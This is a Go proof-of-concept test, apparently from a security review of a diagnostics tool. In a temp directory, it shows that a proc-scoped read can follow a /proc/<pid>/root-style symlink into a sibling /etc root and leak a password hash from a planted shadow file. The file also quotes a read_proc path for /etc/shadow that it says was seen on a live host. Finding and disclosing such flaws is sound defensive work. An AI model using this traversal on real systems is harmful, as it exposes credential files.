// PoC 002: read_proc is not confined to /proc. A path that traverses a
// chroot-style symlink (/proc/<pid>/root, here modelled as proc/1/root -> ..)
// EvalSymlinks-resolves into a SIBLING root (/etc), and because SafeFS checks
// allowed() against the SHARED roots list [/proc,/sys,/etc], the "proc" read
// returns /etc/shadow — password hashes. Same class as production
// read_proc {"path":"1/root/etc/shadow"} observed on the live host.
package poc

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/ASlava12/diagnosis/internal/diag"
)

func TestReadProcEscapesIntoEtcViaSymlink(t *testing.T) {
	base := t.TempDir()
	procDir := filepath.Join(base, "proc")
	etcDir := filepath.Join(base, "etc")
	if err := os.MkdirAll(filepath.Join(procDir, "1"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(etcDir, 0o755); err != nil {
		t.Fatal(err)
	}
	secret := "root:$y$j9T$SALT$HASH:20782:0:99999:7:::"
	if err := os.WriteFile(filepath.Join(etcDir, "shadow"), []byte(secret), 0o640); err != nil {
		t.Fatal(err)
	}
	// proc/1/root -> base  (models /proc/1/root -> /)
	if err := os.Symlink(base, filepath.Join(procDir, "1", "root")); err != nil {
		t.Fatal(err)
	}

	sfs := diag.NewSafeFS(procDir, etcDir) // the same shared-roots model as production

	// What a "proc-scoped" caller asks for: proc/1/root/etc/shadow
	target := filepath.Join(procDir, "1", "root", "etc", "shadow")
	b, err := sfs.ReadFile(target)
	if err != nil {
		t.Fatalf("read failed: %v", err)
	}
	got := string(b)

	resolved, _ := filepath.EvalSymlinks(target)
	t.Logf("requested path        = %s", target)
	t.Logf("after EvalSymlinks    = %s", resolved)
	t.Logf("returned content      = %s", strings.TrimSpace(got))

	if !strings.Contains(got, "$y$") {
		t.Fatalf("expected /etc/shadow hash to leak via a proc-path read, got %q", got)
	}
	t.Logf("CONFIRMED: a proc-scoped path escaped into a sibling /etc root and leaked the shadow hash")
}
